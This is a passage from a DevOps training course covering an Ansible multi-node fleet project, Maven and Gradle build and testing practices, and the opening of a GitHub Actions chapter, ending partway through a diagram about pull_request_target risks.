- [ ] **Never commit plaintext secrets** — use `ansible-vault` or fetch dynamically from Vault/AWS Secrets Manager + **`no_log: true`**.
- [ ] **Pre-flight `validate:`** on every critical config template (`sshd -t`, `nginx -t`, `visudo -cf`, `nft -c`).
- [ ] **Molecule `idempotence` test** must pass `changed=0` on second run; enforce `ansible-lint` in PR CI.
- [ ] **`serial` + `max_fail_percentage: 0`** on production restarts/upgrades; run `--check --diff` for drift visibility.

---

<!-- SOURCE: chapters/phase_05_ansible/05_project_05_ansible_fleet.md -->

# Phase 05 (Part 5) — Industry Project 05: NexusFlow Multi-Node Ansible Fleet Automation

> **Project Directory:** `projects/phase-05-ansible-fleet/`  
> **Builds On:** Phases 01–04 (`nexus-toolkit` units, OpenSSH hardening, NGINX 1.30 configs, `ansible-core 2.22`)

---

## 1. Business Scenario & 2. Problem
**NexusFlow** now runs 4+ Linux servers (`edge-01`, `app-01`, `app-02`, `ops-01`). Applying Phase 01 SSH hardening, Phase 02 NGINX 1.30, and Phase 04 timers manually causes silent drift, inconsistent OpenSSH drop-ins, and outage risk during patching.

## 3. Objectives & 4. Functional Requirements
Automate idempotent multi-node convergence across `edge`, `app`, and `ops` groups with:
- FR-01: Hardened SSH (`01-nexus-hardening.conf.j2` + `sshd -t` pre-flight `validate:`), `chrony`, `journald`, and non-login `nexusapp` (`common_hardening` role).
- FR-02: NGINX 1.30 `http2 on;` reverse proxy templated dynamically per inventory (`nginx_edge` role + `nginx -t` `validate:`).
- FR-03: Deployment of Phase 01 `systemd` health timer (`ops_toolkit` role with `meta: flush_handlers`).
- FR-04: Dynamic AWS EC2 inventory (`amazon.aws.aws_ec2`), pinned `requirements.yml`, rolling updates (`serial: 1`, `max_fail_percentage: 0`), Molecule scaffold, and offline static validator.

## 5. Non-Functional Requirements & 6. Technology Selection
- `host_key_checking = True`, `ForwardAgent=no`, `pipelining = True`, SSH ControlMaster, FQCNs exclusively, zero `ignore_errors: true`, AES-256 Ansible Vault pattern for secrets.
- **`ansible-core 2.22`** chosen for agentless SSH push convergence (pairing naturally with Terraform in Phase 10!).

## 7. Architecture Diagram & 8. Explanation

```mermaid
flowchart TB
    CTL["Control Node (ansible-core 2.22 + ansible-lint + Molecule)"]
    INV["Static Lab Inventory / Dynamic amazon.aws.aws_ec2"]
    SITE["playbooks/site.yml"]
    R1["Role: common_hardening (OpenSSH 01-, chrony, users, journald)"]
    R2["Role: ops_toolkit (Phase 01/04 timers & dirs)"]
    R3["Role: nginx_edge (NGINX 1.30 Jinja2 + validate)"]
    E1["edge-01 (10.20.0.10)"]
    A1["app-01 / app-02 (10.20.16.11-12)"]
    O1["ops-01 (10.20.64.10)"]

    CTL --> INV --> SITE
    SITE --> R1 & R2 & R3
    R1 & R2 --> E1 & A1 & O1
    R3 --> E1
```

## 9. Infrastructure & 10. Folder Structure
Control node: Linux/WSL2 with `ansible-core 2.22` (or Ansible 13+) + Python 3.12–3.14; managed nodes: Ubuntu 26.04/24.04 with SSH + Python 3. Layout: `ansible.cfg`, `requirements.yml`, `inventories/{lab,prod}/`, `playbooks/{site,rolling_app_update}.yml`, `roles/{common_hardening,nginx_edge,ops_toolkit}/`, `molecule/default/`, `scripts/validate_ansible_repo.py`, `tests/test_ansible_project.py`.

## 11–15. Install, Source & Execution
```bash
cd projects/phase-05-ansible-fleet
python3 scripts/validate_ansible_repo.py
python3 -m unittest discover -s tests -v
# On control node with Ansible installed:
ansible-galaxy collection install -r requirements.yml
ansible-playbook -i inventories/lab/hosts.yml playbooks/site.yml --check --diff
ansible-playbook -i inventories/lab/hosts.yml playbooks/rolling_app_update.yml
```

## 16. Testing and Validation
Verified offline against **Python 3.12.10**:
```text
OK: All Ansible FQCN, security, changed_when, dynamic inventory, and Jinja2 checks passed.
Ran 3 tests in 0.025s — OK
```
*(Live SSH convergence, `ansible-lint`, and `molecule test` require a Linux/WSL2 control node with `ansible-core` and Docker/VMs.)*

## 17. Failure Simulation & 18. Troubleshooting
- **Broken Jinja2 template syntax:** `validate: "/usr/sbin/sshd -t -f %s"` blocks overwriting live config—zero lockout!
- **Rolling failure on `app-01`:** `serial: 1` + `max_fail_percentage: 0` stops before touching `app-02`.
- **Second run reports `changed=1`:** Investigate which task lacks idempotency (usually an unguarded `command`/`shell` or timestamped line in template!).

## 19–22. Security, Performance, Cost & Production Deployment
- Security: `host_key_checking = True`, `ForwardAgent=no`, `01-` OpenSSH precedence, Vault + `no_log: true`.
- Performance: `pipelining = True`, `ControlMaster=auto`, `forks = 20`, fact caching (`jsonfile`).
- Cost: **$0** (open-source `ansible-core`). Graduate to **Packer Golden AMIs** (Phase 10–11) and **CI-run Ansible Execution Environments** (Phases 07 & 09).

## 23. Final Deliverables & 24. Interview Discussion
Complete multi-role Ansible fleet repo under `projects/phase-05-ansible-fleet/` (`3/3` offline unit tests passing). Highlight in interviews: **agentless push**, **pre-flight `validate:`**, **`meta: flush_handlers`**, **`serial: 1` + `max_fail_percentage: 0`**, **dynamic `aws_ec2` inventory**, and **Ansible vs Terraform separation of concerns**.

---

<!-- SOURCE: chapters/phase_05_ansible/06_exercises_and_interviews.md -->

# Phase 05 (Part 6) — Practical Exercises and Interview Preparation

## 5.12 Hands-On Practical Exercises (Section H)
- **Beginner:** (1) Convert an INI inventory to YAML; (2) run `ansible all -m ansible.builtin.ping` against a local Vagrant/Docker lab; (3) write an idempotent `user` + `group` playbook; (4) test `group_vars` vs `host_vars` vs `-e` extra-var precedence.
- **Intermediate:** (5) Add a `firewall_nft` role deploying Phase 02 `nftables-edge.conf` with `validate: "nft -c -f %s"`; (6) encrypt a DB password with `ansible-vault encrypt_string` and add `no_log: true`; (7) run `site.yml --check --diff` against 2 VMs and prove run #2 reports `changed=0`; (8) test `ansible-lint` locally and fix any warning.
- **Advanced:** (9) Run full **`molecule test`** against a systemd-enabled Ubuntu container; (10) configure **`amazon.aws.aws_ec2`** dynamic inventory against tagged EC2 instances; (11) simulate a failing `app-01` health check during `rolling_app_update.yml` and confirm `app-02` is untouched; (12) build a containerized **Execution Environment** pinning `ansible-core 2.22` + `requirements.yml`.

## 5.13 Interview Preparation (Section I)
1. **Agentless vs. Agent-Based (Ansible vs. Puppet/Chef)?** Ansible pushes modules via SSH/WinRM/SSM—zero daemon footprint or agent CVE patching on targets. Puppet/Chef pull continuously for self-healing at large scale.
2. **Explain idempotency & `changed_when`.** Converging twice yields `changed=0` on run #2. `ansible.builtin.command`/`shell` always assume `changed=true` unless you specify `changed_when: false` (read-only checks) or a truthful condition.
3. **Why use `defaults/main.yml` instead of `vars/main.yml` in a role?** `defaults/` has the *lowest* precedence so consumers easily override it in `group_vars`/`host_vars`; `vars/` overrides inventory vars, making roles rigid.
4. **How do handlers behave when a play fails halfway?** By default, queued handlers do *not* run after a task failure—leaving configs changed without reloading (use `force_handlers: true` carefully or `meta: flush_handlers`).
5. **What does `serial: 1` + `max_fail_percentage: 0` guarantee?** Updates one host at a time and aborts immediately on the first host failure, keeping remaining replicas serving traffic.
6. **How do you prevent secret leaks in Ansible logs?** Encrypt with `ansible-vault` (AES-256) or fetch from Vault/Secrets Manager at runtime, AND set `no_log: true` on every task touching secret values.
7. **Ansible vs. Terraform — which creates an EC2 instance and VPC?** **Terraform** owns stateful cloud API provisioning; **Ansible** configures OS internals (or bakes Golden AMIs via Packer).
8. **Why does `validate:` on `template:` prevent outages?** Renders to a temp file and executes e.g. `sshd -t -f %s` or `nginx -t` *before* moving over the live config—bad syntax fails safely with zero reload or lockout!
9. **What is Molecule's `idempotence` stage?** Re-runs the converge playbook immediately after the first run and fails CI if *any* task still reports `changed`.
10. **Why is `host_key_checking = False` dangerous?** Disables SSH host verification, enabling man-in-the-middle interception of root/sudo credentials and pushed modules.

---

<!-- SOURCE: chapters/phase_05_ansible/07_phase05_summary_and_references.md -->

# Phase 05 Summary, Checkpoints, and Handoff to Phase 06

- **All 22 of 22 topics completed** (`ansible-core 2.22` / Ansible 13+ baseline, FQCNs, dynamic `amazon.aws.aws_ec2`, Vault, Molecule, `serial` rolling updates).
- **Project 05:** `projects/phase-05-ansible-fleet/` (static validator OK, `3/3` unit tests passing).
- **Handoff to Phase 06:** With Linux (01), Networking/Nginx (02), Git/GitHub (03), Bash/Python (04), and multi-node Ansible (05) complete, **Phase 06 (Build Automation and Application Testing Infrastructure)** moves up into the **software build & quality layer**: Maven, Gradle, multi-module Spring Boot 4.2, JUnit/TestNG, integration/API tests, SonarQube, static analysis, SCA vulnerability scanning, and artifact repositories!

Reply **`CONTINUE TO PHASE 06`** when ready.

---

<!-- SOURCE: chapters/phase_06_build_testing/01_part1_maven_gradle_build.md -->

# Phase 06 — Build Automation and Application Testing Infrastructure

> **Verified Phase 06 Baseline (December 2026):**  
> **Apache Maven:** **`3.9.16`** (active LTS; verified locally!) | `3.10.3` stable | `4.0.0-rc-7` preview  
> **Gradle:** **`9.9.4`** (Kotlin DSL + Groovy 4.0)  
> **Testing & Quality:** **JUnit `6.1.3`** (unified Platform/Jupiter/Vintage, Java 17+ baseline), **JaCoCo `0.8.16`**, **SonarQube Server `2026.6`** / **`2026.5 LTA`**  
> **Application Baseline:** **Spring Boot `4.2.1`** — **Java 25 LTS** target (compatible with **JDK 21.0.12 LTS** verified locally!)  
> **Phase Project:** `projects/phase-06-spring-build-testing/` — *NexusFlow Multi-Module Build & Testing System*

---

## 6.1 Build Automation Fundamentals & Maven Architecture (Topics 1–8)

### A. Fundamentals

Manual `javac` calls collapse the moment a backend pulls in 80 transitive libraries, generates code, runs unit/integration tests, checks coverage, scans CVEs, and packages an executable fat JAR. **Build automation** turns source code into **repeatable, testable, versioned artifacts** identically on every developer laptop and CI runner.

### B. Maven Lifecycles & Reactor Flow

```mermaid
flowchart LR
    V["validate"] --> C["compile"]
    C --> T["test (Surefire: *Test.java)"]
    T --> P["package (JAR / Boot Uber-JAR)"]
    P --> IT["integration-test (Failsafe: *IT.java)"]
    IT --> VER["verify (JaCoCo gate / Enforcer / SCA)"]
    VER --> INS["install (~/.m2 local repo)"]
    INS --> DEP["deploy (Nexus / CodeArtifact / GH Packages)"]
```

- **Three built-in lifecycles:** `clean` (wipe `target/`), `default` (above), `site` (docs/reports).
- **Wrapper (`mvnw`):** Pins the exact Maven version per repo—never rely on whatever `mvn` happens to be installed on a CI runner!
- **Dependency Management & BOMs:** Declare versions once inside `<dependencyManagement>` (or import `spring-boot-dependencies` BOM) so child modules omit duplicate versions and avoid transitive version drift. Use **scopes** deliberately: `compile`, `provided` (provided by container), `runtime`, `test`.
- **Key Plugins:**
  - `maven-surefire-plugin` — fast unit tests (`*Test.java`) in `test` phase.
  - `maven-failsafe-plugin` — integration tests (`*IT.java`) in `integration-test`/`verify` phases (guarantees teardown even if a test fails!).
  - `maven-enforcer-plugin` — enforces Java version, Maven version, and **dependency convergence** (catches conflicting transitive JARs at build time!).
  - `jacoco-maven-plugin` (`0.8.16`) — bytecode instrumentation + hard coverage gate (`verify`).
- **Maven Profiles (`-P`):** Toggle optional slow tasks (`-Psecurity`, `-Pit-tests`) without cluttering default developer builds.
- **Multi-Module Reactor:** Parent aggregator POM (`<packaging>pom</packaging>`) declares `<modules>` (`nexus-common`, `order-service`, `catalog-service`); Maven builds the topological dependency graph and supports parallel builds (`./mvnw -T 1C verify`)!

## 6.2 Gradle 9.9.4 Fundamentals & Build Optimization (Topics 9–10)

**Gradle 9.9.4** (Kotlin DSL `build.gradle.kts` + Groovy 4.0) executes a **task DAG** with **incremental up-to-date checks**, **local/remote build cache** (skips recompiling unchanged subprojects by hashing inputs!), and **configuration cache** (caches the task graph across builds). Always commit `./gradlew` + `gradle/wrapper/gradle-wrapper.properties` + dependency lockfiles.

```kotlin
// Minimal Gradle 9.9.4 Kotlin DSL snippet (build.gradle.kts)
plugins {
    java
    jacoco
    id("org.springframework.boot") version "4.2.1"
    id("io.spring.dependency-management") version "1.1.7"
}
java { toolchain { languageVersion = JavaLanguageVersion.of(25) } }
tasks.test { useJUnitPlatform(); finalizedBy(tasks.jacocoTestReport) }
```

**Top Build Optimizations (Maven & Gradle):**
1. Parallelize independent modules (`mvn -T 1C` / Gradle `--parallel`).
2. Warm CI dependency caches (`~/.m2/repository` or `~/.gradle/caches` — implemented in **Phase 07**!).
3. Separate fast **unit tests** (`< 30s` on every save) from **integration tests** (`verify` / PR gate).
4. Enable reproducible timestamps: `<project.build.outputTimestamp>2026-12-23T00:00:00Z</project.build.outputTimestamp>`.

---

<!-- SOURCE: chapters/phase_06_build_testing/02_part2_testing_quality_artifacts.md -->

# Phase 06 (Part 2) — Testing Pyramid, Coverage, SonarQube, Security Scanning, and Artifacts

## 6.3 JUnit 6, TestNG, Integration Testing, and API Testing (Topics 11–14)

```mermaid
flowchart TB
    E2E["E2E / Contract Tests (Few, Slow, Real Stack)"]
    INT["Integration Tests: @WebMvcTest / @SpringBootTest / Testcontainers (Medium)"]
    UNIT["Unit Tests: JUnit 6.1.3 / Mockito (Many, Milliseconds, Isolated)"]
    E2E --> INT --> UNIT
```

> **Modern Shift — JUnit 6.1.3 Unifies JUnit 5:**  
> **JUnit 6** (`6.1.3`, Dec 2026) sets a **Java 17+ baseline** and unifies Platform, Jupiter, and Vintage under a single version number (`org.junit:junit-bom:6.1.3`)—simplifying BOM management across Spring Boot 4.x projects!

- **JUnit 6 vs. TestNG:** **JUnit 6** is the overwhelming default for Spring Boot, Kotlin, and Quarkus (`@ParameterizedTest`, extensions, native Spring integration). **TestNG** remains common primarily in legacy QA/Selenium suites requiring complex XML suite groups and parallel method orchestration.
- **Integration Testing with Testcontainers:** Replace inaccurate H2 in-memory substitutes with **real disposable PostgreSQL, Redis, or Kafka Docker containers** started per test run (`@ServiceConnection` in Spring Boot!) so SQL dialects, migrations, and Kafka serialization match production!
- **API Testing:** Use **`MockMvc`** (controller slice via `@WebMvcTest`), **`RestAssured`** / Spring **`RestTestClient`**, or OpenAPI schema validation to assert status codes, error envelopes, and auth rules.

## 6.4 Coverage, SonarQube, Static Analysis, and SCA (Topics 15–18)

| Layer | Standard Tool | Gate Purpose |
| :--- | :--- | :--- |
| **Test Coverage** | **JaCoCo `0.8.16`** | Line & branch coverage gates (target `>= 75–80%` on business logic; **avoid chasing 100%** via getter/DTO noise!) |
| **Code Quality & SAST** | **SonarQube Server `2026.6` / `2026.5 LTA`** | *Clean as You Code* quality gates (new-code bugs=0, vulns=0, hotspots reviewed, coverage >=80%, duplication <3%) |
| **Bytecode/Style Lint** | SpotBugs / Checkstyle / PMD | Catch null dereferences, resource leaks, style drift during `mvn verify` |
| **SCA (Dependency CVEs)** | **Trivy `fs`**, OWASP Dependency-Check, Dependabot | Flag known CVEs in transitive JARs / `pom.xml` / `uv.lock` / `package-lock.json` before release! |

```bash
# Run SonarQube analysis locally / in CI against Maven reactor
mvn -B verify org.sonarsource.scanner.maven:sonar-maven-plugin:sonar \
  -Dsonar.projectKey=nexusflow-backend \
  -Dsonar.host.url="${SONAR_HOST_URL}" \
  -Dsonar.token="${SONAR_TOKEN}"
```

## 6.5 Artifact Repositories & Build Reproducibility (Topics 19–20)

**Never deploy JARs/wheels directly from developer laptops!** Publish signed, immutable versioned artifacts once from CI into a centralized repository (**GitHub Packages**, **AWS CodeArtifact**, **Sonatype Nexus**, or **JFrog Artifactory**):
- **Release (`1.2.0`):** immutable — overwrite forbidden!
- **Snapshot (`1.3.0-SNAPSHOT`):** mutable dev builds only; **never deploy SNAPSHOTs to production!**
- **Reproducibility Checklist:** Pin Wrapper (`mvnw`/`gradlew`), pin plugin versions explicitly (no `LATEST`), commit `project.build.outputTimestamp`, use Maven Enforcer (`dependencyConvergence`), archive SHA-256 checksums & SBOM (Phase 15!).

---

<!-- SOURCE: chapters/phase_06_build_testing/03_industry_tradeoffs_best_practices.md -->

# Phase 06 (Part 3) — Industry Application, Trade-Offs, and Best Practices

## 6.6 Industry-Level Application (Section D)
- **Startups:** Maven Wrapper or Gradle Wrapper + JUnit 6 + Dependabot + GitHub Packages (zero self-hosted Nexus overhead).
- **SaaS:** Multi-module builds, **Testcontainers** against real PostgreSQL/Kafka, SonarQube Cloud/LTA quality gates on *New Code*.
- **FinTech:** Mandatory reproducible builds, **AWS CodeArtifact / Artifactory** internal proxies (air-gapped/vetted upstream mirrors), strict CVE gates (`CVSS >= 7` fails CI!), signed artifacts & SBOMs (Phase 15).
- **AI / Python Crossover:** Mirror the exact same discipline for **FastAPI/ML** repos (`uv.lock`, `ruff`, `pytest --cov`, `pip-audit`/Trivy `fs`, immutable wheel/container registries!).

## 6.7 Trade-Off Analyses (Section E)

### Maven 3.9/3.10 vs. Gradle 9.9
| Dimension | **Apache Maven (`3.9.16` / `3.10.3`)** | **Gradle (`9.9.4`)** |
| :--- | :--- | :--- |
| **Learning curve & predictability** | **Best** (strict XML conventions) | Medium–High (DSL flexibility can sprawl) |
| **Incremental build speed / cache** | Moderate (plugin-dependent; `mvnd` helps) | **Best** (build cache + configuration cache!) |
| **Enterprise Java ubiquity** | **Dominant** in Spring Boot enterprises | Dominant in Android, Kotlin, huge polyglot monorepos |
| **Maintenance risk** | **Very low** | Higher across major Gradle upgrades |

**Verdict:** Default to **Maven** (`mvnw`) for standard Spring Boot microservices (clarity & convention); choose **Gradle 9** for huge multi-module repos needing remote build caching, Android, or Kotlin-heavy stacks.

## 6.8 Production Best Practices Checklist (Section G)
- [ ] Commit `mvnw` / `gradlew` wrapper scripts; pin every plugin version explicitly.
- [ ] Separate fast unit tests (`*Test`, Surefire) from integration tests (`*IT`, Failsafe + Testcontainers).
- [ ] Enforce **JaCoCo branch/line coverage** + **SonarQube *Clean as You Code*** on new code rather than blocking legacy files abruptly.
- [ ] Run **Maven Enforcer** (`requireJavaVersion`, `requireMavenVersion`, `dependencyConvergence`).
- [ ] Set `<project.build.outputTimestamp>` for bit-reproducible JARs; **never ship `-SNAPSHOT` to prod**.
- [ ] Scan transitive dependencies in CI (`Trivy fs` / Dependabot / OWASP Dependency-Check).

---

<!-- SOURCE: chapters/phase_06_build_testing/04_project_06_spring_build_testing.md -->

# Phase 06 (Part 4) — Industry Project 06: NexusFlow Multi-Module Build & Testing System

> **Project Directory:** `projects/phase-06-spring-build-testing/`  
> **Verified Baseline:** **Apache Maven `3.9.16`**, **JDK `21.0.12.1 LTS`** (compatible with Java 25 LTS), **JUnit `6.1.3`**, **JaCoCo `0.8.16`**, **SonarQube `2026.5 LTA` / `2026.6`**, **Gradle `9.9.4`** comparison

---

## 1–2. Business Scenario & Problem
As **NexusFlow** grows into shared domain libraries (`nexus-common`) plus multiple microservices (`order-service`, `catalog-service`), duplicate `Money` math causes rounding drift, builds fail unpredictably across laptops due to unpinned plugins, and CVEs or low-coverage code slip into `main`.

## 3–6. Objectives, Requirements & Technology Selection
- Multi-module Maven reactor (`nexus-common`, `order-service`, `catalog-service`) with centralized BOM (`junit-bom:6.1.3`), `<project.build.outputTimestamp>`, `maven-enforcer-plugin` (`dependencyConvergence`), **Surefire (`*Test`)** + **Failsafe (`*IT`)**, **JaCoCo `0.8.16`** (`>= 80%` line ratio), `-Psecurity` OWASP profile (`failBuildOnCVSS=7`), **SonarQube** config (`sonar.qualitygate.wait=true`, token via env only), and a **Gradle 9.9.4 Kotlin DSL** equivalent (`gradle-alt/build.gradle.kts`).

## 7–8. Architecture Diagram

```mermaid
flowchart LR
    PAR["Parent Reactor pom.xml (BOM + Enforcer + JaCoCo 0.8.16 + Reproducible Timestamp)"]
    COM["nexus-common (Money record)"]
    ORD["order-service (OrderCalculator)"]
    CAT["catalog-service (CatalogPricing)"]
    PAR --> COM
    COM --> ORD & CAT
    ORD & CAT --> GATE["mvn -B -T 1C verify (Surefire + Failsafe + JaCoCo >=80% + SonarQube)"]
    GATE --> SEC["-Psecurity (OWASP failBuildOnCVSS >= 7) -> Artifact Repo"]
```

## 9–15. Layout, Installation & Execution
```text
projects/phase-06-spring-build-testing/
├── pom.xml | sonar-project.properties | README.md
├── nexus-common/    (pom.xml, Money.java, MoneyTest.java)
├── order-service/   (pom.xml, OrderCalculator.java, OrderCalculatorTest.java)
├── catalog-service/ (pom.xml, CatalogPricing.java, CatalogPricingTest.java)
├── gradle-alt/build.gradle.kts
├── scripts/validate_maven_project.py
└── tests/test_build_project.py
```
```bash
python3 scripts/validate_maven_project.py
python3 -m unittest discover -s tests -v
mvn -B -T 1C verify          # Requires Maven Central access
mvn -B -Psecurity verify     # Adds OWASP Dependency-Check CVE gate
```

## 16. Testing & Validation
- Verified locally with **Apache Maven `3.9.16`** + **Eclipse Adoptium JDK `21.0.12.1`**:
  - `validate_maven_project.py`: **OK** (XML well-formedness, reproducible timestamp, JUnit `6.1.3`, JaCoCo `0.8.16`, Enforcer, SonarQube token hygiene).
  - `test_build_project.py`: compiles all 3 production Java modules cleanly using `javac --release 21`.
  - *(Note: full `mvn verify` with JUnit 6.1.3/JaCoCo/SonarQube/OWASP downloads runs in CI/online environments — automated in **Phase 07**!)*

## 17–24. Failures, Security, Cost, Deployment & Interview Talking Points
- **Failure drills:** drop line coverage below 80% → JaCoCo `check` fails `verify`; introduce conflicting transitive version → Enforcer `dependencyConvergence` fails fast; commit `sonar.token=` → validator blocks.
- **Cost & deployment:** **$0** open-source build stack; publish immutable release JARs once to **GitHub Packages / AWS CodeArtifact** (never from laptops!).
- **Interview highlight:** Explain why *Surefire* vs *Failsafe* separation matters, how *Maven Enforcer* prevents runtime `NoSuchMethodError` JAR hell, *Clean as You Code* in SonarQube, and Maven vs Gradle 9 build-cache trade-offs.

---

<!-- SOURCE: chapters/phase_06_build_testing/05_exercises_and_interviews.md -->

# Phase 06 (Part 5) — Practical Exercises and Interview Preparation

## 6.9 Practical Exercises (Section H)
- **Beginner:** (1) Run `mvn -v` and inspect `mvn help:effective-pom`; (2) explain `compile` vs `provided` vs `test` scope; (3) write a JUnit 6 `@ParameterizedTest` covering `Money.add()`; (4) compare Maven `pom.xml` with `gradle-alt/build.gradle.kts`.
- **Intermediate:** (5) Add a JaCoCo `BRANCH` coverage minimum of `0.70`; (6) trigger a Maven Enforcer failure by requesting an old Java range; (7) add a `@WebMvcTest` or `MockMvc` slice test for `OrderController` (from Phase 02); (8) run `trivy fs .` locally or in CI.
- **Advanced:** (9) Add a **Testcontainers PostgreSQL** `*IT.java` run via `maven-failsafe-plugin`; (10) stand up SonarQube LTA in Docker and enforce a PR Quality Gate; (11) verify bit-identical SHA-256 checksums across two consecutive Maven builds using `project.build.outputTimestamp`; (12) publish a release JAR to GitHub Packages / CodeArtifact from CI only.

## 6.10 Interview Preparation (Section I)
1. **Maven `test` vs. `verify`?** `test` runs Surefire unit tests only; `verify` runs `package` → `integration-test` (Failsafe) → post-checks (JaCoCo coverage, Enforcer, SpotBugs, Sonar prep). Always use `verify` in CI!
2. **Why commit `mvnw` / `gradlew`?** Guarantees identical build-tool versions on every laptop and CI runner—eliminating "works on my machine" plugin drift.
3. **What causes `NoSuchMethodError` in production JARs?** Transitive dependency version conflict! Catch it at build time via Maven Enforcer **`dependencyConvergence`** and BOM alignment.
4. **Why separate Surefire (`*Test`) and Failsafe (`*IT`)?** Surefire aborts immediately during `test`; Failsafe guarantees `post-integration-test` teardown (stopping Testcontainers!) even when an integration test fails, then fails in `verify`.
5. **What is *Clean as You Code* in SonarQube?** Enforces strict quality gates on *new/modified code* (0 bugs/vulns, >=80% coverage, <3% duplication) so teams improve continuously without getting blocked by 10-year-old legacy files.
6. **Maven vs. Gradle 9?** Maven offers stricter conventions and lower upgrade churn; Gradle 9.9 offers faster incremental builds via build cache & configuration cache plus strong Kotlin DSL ergonomics.
7. **Why avoid H2 in-memory DBs for integration tests?** H2 diverges from PostgreSQL SQL dialect, JSONB, locking, and Flyway migrations—**Testcontainers** runs real disposable PostgreSQL so prod bugs surface in CI!
8. **SNAPSHOT vs. Release artifacts?** SNAPSHOTs are mutable dev builds; Releases are immutable versioned artifacts deployed once and promoted dev → staging → prod.

---

<!-- SOURCE: chapters/phase_06_build_testing/06_phase06_summary_and_references.md -->

# Phase 06 Summary, Checkpoints, and Handoff to Phase 07

- **All 20 of 20 topics completed** (Maven `3.9.16`/`3.10.3`/`4.0-rc`, Gradle `9.9.4`, **JUnit `6.1.3`**, TestNG, Testcontainers, **JaCoCo `0.8.16`**, **SonarQube `2026.5 LTA`/`2026.6`**, static analysis, SCA, artifact repos, reproducible builds).
- **Project 06:** `projects/phase-06-spring-build-testing/` (verified with Maven `3.9.16`, JDK `21.0.12.1`, static policy validator, and `javac --release 21`!).
- **Handoff to Phase 07:** Next is the flagship **CI/CD deep dive — Phase 07: GitHub Actions — Complete CI/CD Engineering** (covering all 9 subsections A–I, 8 practical projects across Java/Python/Frontend/AI/Docker/AWS/K8s/Terraform, deep security hardening, and GitHub Actions vs Jenkins!).

Reply **`CONTINUE TO PHASE 07`** when ready.

---

<!-- SOURCE: chapters/phase_07_github_actions/01_subsection_a_fundamentals.md -->

# Phase 07 — GitHub Actions: Complete CI/CD Engineering

> **Verified Phase 07 Baseline (December 2026 — Node.js 24 & ESM Era):**  
> `actions/checkout@v7` | `actions/setup-java@v6` | `actions/setup-python@v7` | `actions/setup-node@v7` | `actions/cache@v6` | `actions/upload-artifact@v4+` | `github/codeql-action@v4` | `actions/attest-build-provenance@v4` (wraps `actions/attest`) | `docker/build-push-action@v6+` | `aws-actions/configure-aws-credentials@v4`  
> **Self-Hosted Runner Minimum:** **`>= 2.327.1`** for Node.js 24 actions!  
> **Companion Project Suite:** `projects/phase-07-github-actions/` (**8 executable CI/CD workflows + composite action + security validator**)

---

## 7.1 Subsection A — GitHub Actions Fundamentals

### A. Architecture & Execution Lifecycle

GitHub Actions is an **event-driven CI/CD orchestration engine** tightly integrated into GitHub repositories, rulesets, environments, and security scanning. Workflows live as YAML files under `.github/workflows/*.yml`.

```mermaid
flowchart LR
    EVT["Event (push, pull_request, release, schedule, dispatch)"] --> CTL["GitHub Actions Control Plane"]
    CTL --> J1["Job A (runs-on: ubuntu-latest — ephemeral VM)"]
    CTL --> J2["Job B (parallel — needs: [])"]
    J1 & J2 --> J3["Job C (needs: [A, B])"]
    J3 --> ENV["GitHub Environment Gate (approval + scoped secrets + OIDC)"]
    J1 -. "actions/upload-artifact / actions/cache@v6" .-> STG["Artifact & v2 Cache Storage"]
    STG -.-> J3
```

**Core Hierarchy:** `Event` → `Workflow` (`.yml`) → `Job` (runs on one isolated **runner** VM, parallel by default!) → `Step` (shell `run:` or reusable `uses:` **Action**) → `Artifacts` / `Cache` / `Job Outputs`.

### B. Runners: GitHub-Hosted vs. Self-Hosted

| Dimension | **GitHub-Hosted Runners** | **Self-Hosted Runners (ARC / EC2)** |
| :--- | :--- | :--- |
| **Isolation** | **Fresh ephemeral VM per job**, destroyed after | Must be **ephemeral (`--ephemeral` / Kubernetes ARC!)** — persistent runners leak secrets between jobs! |
| **VPC / GPU Access** | No private VPC or GPUs (except larger paid tiers) | **Direct private VPC/EKS & GPU access** for ML evals/internal deploys |
| **Maintenance** | Zero (GitHub patches OS & runner) | You patch OS, Docker, runner **`>= 2.327.1`**, and egress |
| **Public Repo Security** | Safe for external forks | **NEVER attach persistent self-hosted runners to public repos!** |

### C. Environment Variables, Contexts, Expressions, and Workflow Commands

- **Env precedence:** step `env:` > job `env:` > workflow `env:`.
- **Key contexts:** `github.*` (`sha`, `ref`, `actor`, `event_name`), `env.*`, `vars.*` (non-secret repo/org vars), `secrets.*`, `needs.<job>.outputs.<key>`, `steps.<id>.outputs.<key>`, `matrix.*`, `runner.os`.
- **Modern workflow commands (replace deprecated `::set-output`!):**
  ```bash
  echo "version=1.2.3" >> "$GITHUB_OUTPUT"
  echo "APP_ENV=staging" >> "$GITHUB_ENV"
  echo "### Build Summary" >> "$GITHUB_STEP_SUMMARY"
  ```
- **Artifacts vs. Cache:**
  - **Cache (`actions/cache@v6`, v2 cache API):** speeds up *re-downloadable dependencies* (`~/.m2`, `uv`, `node_modules`) — cache misses must **never** break a build!
  - **Artifacts (`actions/upload-artifact@v4+`, `v1–v3` deprecated):** passes **build outputs** (JARs, coverage XML, SBOMs, eval reports) between jobs or for audit retention (`retention-days: 14`).

---

<!-- SOURCE: chapters/phase_07_github_actions/02_subsection_b_triggers.md -->

# Phase 07 (Part 2) — Subsection B: Workflow Triggers & Security Implications

## 7.2 Complete Trigger Matrix

| Trigger | Fires When | Classic Use | Security Risk |
| :--- | :--- | :--- | :--- |
| **`push`** | Commit pushed to matching branch/tag | Build, publish image on `main`/`v*` | Low–Medium (trusted write access) |
| **`pull_request`** | PR opened/updated/reopened | CI tests, lint, plan (read-only token, **no secrets for forks!**) | Low (runs **merged PR commit** safely sandboxed) |
| **`pull_request_target`** | PR event, running **base-branch workflow** | Label PRs, comment welcome message | **CRITICAL ("pwn request")** — holds **write token & secrets**! |
| **`workflow_dispatch`** | Manual UI / API trigger with typed `inputs:` | Hotfix deploys, rollbacks, ad-hoc evals | Guard via Environment approvals |
| **`schedule`** | Cron (UTC; **not exact-to-the-second!**) | Nightly CVE scans, ML drift checks, Dependabot | Can drop during heavy load |
| **`release`** | GitHub Release published/prereleased | Publish packages, deploy prod tag | Verify Tag Ruleset protection! |
| **`workflow_call`** | Called by another workflow (reusable!) | Enterprise shared CI templates | Pin callee ref/SHA |
| **`workflow_run`** | After another workflow completes | Follow-up comment/deploy after untrusted PR CI | **High** if blindly extracting untrusted artifacts/code! |
| **`repository_dispatch`** | External webhook/API event | Cross-repo GitOps promotion | Restrict token scope & validate payload |

### The "Pwn Request" Exploit (`pull_request_target` + Checkout)

```mermaid
flowchart LR
    ATK["External Fork PR (malicious pom.xml / build script)"] --> PRT["pull_request_target (BASE token = write + SECRETS exposed!)"]
